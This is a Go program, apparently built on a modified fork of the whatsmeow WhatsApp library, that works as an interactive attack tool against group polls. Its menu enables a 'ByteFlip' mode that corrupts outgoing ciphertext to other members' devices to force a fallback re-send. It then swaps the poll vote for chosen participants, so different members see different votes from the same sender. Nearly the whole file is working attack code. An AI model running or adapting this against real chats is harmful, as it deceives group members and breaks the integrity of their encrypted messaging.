package main

import (
	"bufio"
	"context"
	"fmt"
	"os"
	"os/signal"
	"sort"
	"strconv"
	"strings"
	"syscall"

	_ "github.com/mattn/go-sqlite3"
	"github.com/mdp/qrterminal"
	"go.mau.fi/whatsmeow"
	waE2E "go.mau.fi/whatsmeow/proto/waE2E"
	"go.mau.fi/whatsmeow/store/sqlstore"
	"go.mau.fi/whatsmeow/types"
	"go.mau.fi/whatsmeow/types/events"
	waLog "go.mau.fi/whatsmeow/util/log"
	"google.golang.org/protobuf/proto"
)

var voteManipulationMap = make(map[string]bool)

var groupAddress types.JID

// pollContext remembers the poll we are currently voting on, so the
// plaintext modifier can build a manipulated vote during the E2EE fallback.
type pollContext struct {
	info    types.MessageInfo
	options []string
}

var currentPoll *pollContext

type AttackMode int

const (
	ModeNone     AttackMode = iota
	ModeByteFlip            // Flip first byte of ciphertext to cause decryption failure and fallback to E2EE
)

var currentAttackMode = ModeNone

func attackModeName(m AttackMode) string {
	switch m {
	case ModeNone:
		return "None"
	case ModeByteFlip:
		return "ByteFlip"
	default:
		return "Unknown"
	}
}

func eventHandler(evt interface{}) {
	switch v := evt.(type) {
	case *events.Message:
		fmt.Println("Received a message!", v.Message.GetConversation())
	}
}

// extractPollOptions returns the option names of an incoming poll,
// or nil if the message is not a poll.
func extractPollOptions(msg *events.Message) []string {
	var options []string
	switch {
	case msg.Message.GetPollCreationMessageV3() != nil:
		for _, opt := range msg.Message.GetPollCreationMessageV3().GetOptions() {
			options = append(options, opt.GetOptionName())
		}
	case msg.Message.GetPollCreationMessageV2() != nil:
		for _, opt := range msg.Message.GetPollCreationMessageV2().GetOptions() {
			options = append(options, opt.GetOptionName())
		}
	case msg.Message.GetPollCreationMessage() != nil:
		for _, opt := range msg.Message.GetPollCreationMessage().GetOptions() {
			options = append(options, opt.GetOptionName())
		}
	}
	return options
}

func voteForPoll(client *whatsmeow.Client, evt interface{}) {
	msg, ok := evt.(*events.Message)
	if !ok {
		return
	}

	pollOptions := extractPollOptions(msg)
	if len(pollOptions) == 0 {
		return
	}

	// Remember the poll so the E2EE fallback path can build manipulated votes.
	currentPoll = &pollContext{info: msg.Info, options: pollOptions}

	// Honest vote: always option 0. Participants flagged in
	// voteManipulationMap only get a different vote via the
	// ByteFlip / E2EE-fallback attack while it is active.
	pollVoteMsg, err := client.BuildPollVote(context.Background(), &msg.Info, []string{pollOptions[0]})
	if err != nil {
		fmt.Println("vote build failed:", err)
		return
	}

	if _, err := client.SendMessage(context.Background(), groupAddress, pollVoteMsg); err != nil {
		fmt.Println("send failed:", err)
	} else {
		fmt.Printf("Incoming poll detected (%d options) - voted for option 0 (%q).\n", len(pollOptions), pollOptions[0])
	}
}

func main() {
	dbLog := waLog.Stdout("Database", "ERROR", false)
	ctx := context.Background()
	container, err := sqlstore.New(ctx, "sqlite3", "file:examplestore.db?_foreign_keys=on", dbLog)
	if err != nil {
		panic(err)
	}
	// If you want multiple sessions, remember their JIDs and use .GetDevice(jid) or .GetAllDevices() instead.
	deviceStore, err := container.GetFirstDevice(ctx)
	if err != nil {
		panic(err)
	}
	//Set to "DEBUG" to see group IDs (1234..@g.us)
	clientLog := waLog.Stdout("Client", "ERROR", false)
	client := whatsmeow.NewClient(deviceStore, clientLog)
	client.AddEventHandler(eventHandler)

	client.AddEventHandler(func(evt interface{}) {
		voteForPoll(client, evt)
	})

	if client.Store.ID == nil {
		qrChan, _ := client.GetQRChannel(context.Background())
		err = client.Connect()
		if err != nil {
			panic(err)
		}
		for evt := range qrChan {
			if evt.Event == "code" {
				fmt.Println("QR code:", evt.Code)
				qrterminal.GenerateHalfBlock(evt.Code, qrterminal.L, os.Stdout)
			} else {
				fmt.Println("Login event:", evt.Event)
			}
		}
	} else {
		err = client.Connect()
		if err != nil {
			panic(err)
		}
	}

	// Keep decrypt-fail bubbles hidden unless explicitly enabled.
	client.DecryptFailBubble = false

	menu(client)
	c := make(chan os.Signal, 1)
	signal.Notify(c, os.Interrupt, syscall.SIGTERM)
	<-c
	client.Disconnect()
}

func menu(client *whatsmeow.Client) {
	reader := bufio.NewReader(os.Stdin)
	if groupAddress.IsEmpty() {
		fmt.Print("No address set. Enter address (e.g., <group_id>@g.us for groups or <phone_number>@s.whatsapp.net for users): ")
		addr, _ := reader.ReadString('\n')
		addr = strings.TrimSpace(addr)
		jid, err := types.ParseJID(addr)
		if err != nil {
			fmt.Println("Invalid JID:", err)
			os.Exit(1)
		}
		groupAddress = jid
		populateModifierMap(client, groupAddress)
	}

	for {
		var targetType string
		if groupAddress.IsEmpty() {
			targetType = "unset"
		} else if groupAddress.Server == types.GroupServer {
			targetType = "group"
		} else {
			targetType = "user"
		}

		active := 0
		manipulated := 0
		for _, v := range voteManipulationMap {
			active++
			if v {
				manipulated++
			}
		}

		fmt.Printf("\nStatus: target=%s | mode=%s | devices=%d active, %d excluded | manipulated votes=%d\n",
			targetType, attackModeName(currentAttackMode), active, manipulated,
		)
		fmt.Println("\n--- Main Menu ---")
		fmt.Println("1. Activate/Deactivate Attack (currently", attackModeName(currentAttackMode), ")")
		fmt.Println("2. Set address")
		fmt.Println("3. Set vote manipulation per participant (true/false)")
		fmt.Println("4. Exit")
		fmt.Print("Choice: ")

		line, _ := reader.ReadString('\n')
		choice, _ := strconv.Atoi(strings.TrimSpace(line))

		switch choice {
		case 1:
			fmt.Println("\n--- Attack Modes ---")
			fmt.Println("1. None - baseline (no modification)")
			fmt.Println("2. ByteFlip - corrupt ciphertext to trigger E2EE fallback")
			fmt.Print("Choice: ")
			mLine, _ := reader.ReadString('\n')
			mChoice, _ := strconv.Atoi(strings.TrimSpace(mLine))
			switch mChoice {
			case 1:
				currentAttackMode = ModeNone
			case 2:
				currentAttackMode = ModeByteFlip
			default:
				fmt.Println("Unknown choice - keeping previous mode.")
			}
			setupCallbacksForMode(client, currentAttackMode)
		case 2:
			fmt.Print("Enter address (e.g., <group_id>@g.us for groups or <phone_number>@s.whatsapp.net for users), (0 to cancel): ")
			addr, _ := reader.ReadString('\n')
			addr = strings.TrimSpace(addr)
			if addr == "0" || addr == "" {
				fmt.Println("Nothing changed.")
				continue
			}
			jid, err := types.ParseJID(addr)
			if err != nil {
				fmt.Println("Invalid JID:", err)
				continue
			}
			groupAddress = jid
			fmt.Println("Address set to:", groupAddress)
			populateModifierMap(client, groupAddress)
			continue
		case 3:
			if groupAddress.IsEmpty() {
				fmt.Println("Set the address first (option 2).")
				continue
			}
			setVoteManipulation(client, reader)
		case 4:
			fmt.Println("Exiting...")
			client.Disconnect()
			os.Exit(0)
		default:
			fmt.Println("Unknown choice - try again.")
		}

	}
}

// setVoteManipulation lets the user set, per participant, whether the vote
// that participant receives should be the correct one (false) or a
// manipulated one with a different poll option (true).
func setVoteManipulation(client *whatsmeow.Client, r *bufio.Reader) {
	if len(voteManipulationMap) == 0 {
		populateModifierMap(client, groupAddress)
	}

	keys := make([]string, 0, len(voteManipulationMap))
	for key := range voteManipulationMap {
		keys = append(keys, key)
	}
	sort.Strings(keys)

	if len(keys) == 0 {
		fmt.Println("No participants found.")
		return
	}

	fmt.Println("\n--- Participants & Vote Manipulation ---")
	for i, key := range keys {
		state := "false - correct vote (will get option 0)"
		if voteManipulationMap[key] {
			state = "true  - MANIPULATED vote (other option)"
		}
		fmt.Printf("%d. %s : %s\n", i+1, key, state)
	}
	fmt.Print("Choose a participant (0 to cancel): ")

	line, _ := r.ReadString('\n')
	choice, _ := strconv.Atoi(strings.TrimSpace(line))
	if choice == 0 {
		return
	}
	if choice < 1 || choice > len(keys) {
		fmt.Println("Choice out of range.")
		return
	}

	selectedKey := keys[choice-1]
	fmt.Print("Manipulate the vote for this participant? (y/n): ")
	ans, _ := r.ReadString('\n')
	ans = strings.ToLower(strings.TrimSpace(ans))
	switch ans {
	case "y", "yes", "true", "1":
		voteManipulationMap[selectedKey] = true
		fmt.Println("Participant will receive a manipulated vote (option other than 0).")
	case "n", "no", "false", "0":
		voteManipulationMap[selectedKey] = false
		fmt.Println("Participant will receive the correct vote (option 0).")
	default:
		fmt.Println("Unknown input - nothing changed.")
	}
}

func setupCallbacksForMode(client *whatsmeow.Client, mode AttackMode) {
	client.PlaintextModifierCallback = nil
	client.ByteFlipCallback = nil
	client.ParticipantFilterCallback = nil
	client.PreRetryCallback = nil

	if mode == ModeNone {
		return
	}

	messageModifier(client)

	if mode == ModeByteFlip {
		client.ByteFlipCallback = func(jid types.JID, ciphertext []byte) []byte {
			if isOwnDevice(client, jid) {
				return ciphertext
			}
			if len(ciphertext) > 0 {
				ciphertext[0] ^= 0xFF
			}
			return ciphertext
		}
	}
}

func messageModifier(client *whatsmeow.Client) {
	client.PlaintextModifierCallback = func(jid types.JID, original []byte) []byte {
		// Normalize LID to PN for consistent keying.
		var keyJID types.JID
		if jid.Server == types.HiddenUserServer {
			pn, err := client.Store.LIDs.GetPNForLID(context.Background(), jid)
			if err != nil {
				fmt.Println("Error resolving LID to PN JID:", err)
				return original
			}
			if pn.IsEmpty() {
				fmt.Println("Resolved PN JID is empty")
				return original
			}
			keyJID = pn
			keyJID.Device = jid.Device
			keyJID.RawAgent = jid.RawAgent
		} else {
			keyJID = jid
		}

		manipulateVote := voteManipulationMap[keyJID.String()]

		if !manipulateVote {
			return original
		}

		// build manipulated poll vote
		voteMsg, _ := client.BuildPollVote(context.Background(), &currentPoll.info, []string{currentPoll.options[1]})

		if b, err := proto.Marshal(voteMsg); err == nil {
			return b
		}
		return original
	}

	client.ParticipantFilterCallback = func(allDevices []types.JID) []types.JID {
		var filtered []types.JID
		for _, d := range allDevices {
			filtered = append(filtered, d)
		}
		return filtered
	}

	client.PreRetryCallback = func(
		receipt *events.Receipt,
		messageID types.MessageID,
		retryCount int,
		originalMsg *waE2E.Message,
	) bool {
		base := receipt.Sender
		if base.Server == types.HiddenUserServer {
			if pn, err := client.Store.LIDs.GetPNForLID(context.Background(), base); err == nil && !pn.IsEmpty() {
				pn.Device = base.Device
				pn.RawAgent = base.RawAgent
			}
		}
		return true
	}
}

func populateModifierMap(client *whatsmeow.Client, groupJID types.JID) {
	ctx := context.Background()

	meta, err := client.GetGroupInfo(ctx, groupJID)
	if err != nil {
		fmt.Println("Could not fetch group info:", err)
		return
	}

	var participants []types.JID
	for _, p := range meta.Participants {
		userJID := p.JID.ToNonAD()
		if client.Store.ID != nil && userJID.User == client.Store.ID.User {
			continue
		}
		participants = append(participants, userJID)
	}

	devices, err := client.GetUserDevicesContext(ctx, participants)
	if err != nil {
		fmt.Println("Could not fetch devices:", err)
		return
	}
	// Everyone starts with the correct vote (false).
	newMap := make(map[string]bool, len(devices))
	for _, dev := range devices {
		newMap[deviceKey(client, dev)] = false
	}

	voteManipulationMap = newMap
	fmt.Printf("Vote map filled with %d devices.\n", len(voteManipulationMap))
}

func deviceKey(client *whatsmeow.Client, jid types.JID) string {
	nj := normalizeToPNWithDevice(client, jid)
	return nj.String()
}

func normalizeToPNWithDevice(client *whatsmeow.Client, jid types.JID) types.JID {
	res := jid
	if jid.Server == types.HiddenUserServer {
		if pn, err := client.Store.LIDs.GetPNForLID(context.Background(), jid); err == nil && !pn.IsEmpty() {
			pn.Device = jid.Device
			pn.RawAgent = jid.RawAgent
			res = pn
		}
	}
	return res
}

// isOwnDevice reports whether jid belongs to this account (any linked device).
func isOwnDevice(client *whatsmeow.Client, jid types.JID) bool {
	if client.Store == nil || client.Store.ID == nil {
		return false
	}
	if jid.User == client.Store.ID.User {
		return true
	}
	nj := normalizeToPNWithDevice(client, jid)
	return nj.User == client.Store.ID.User
}
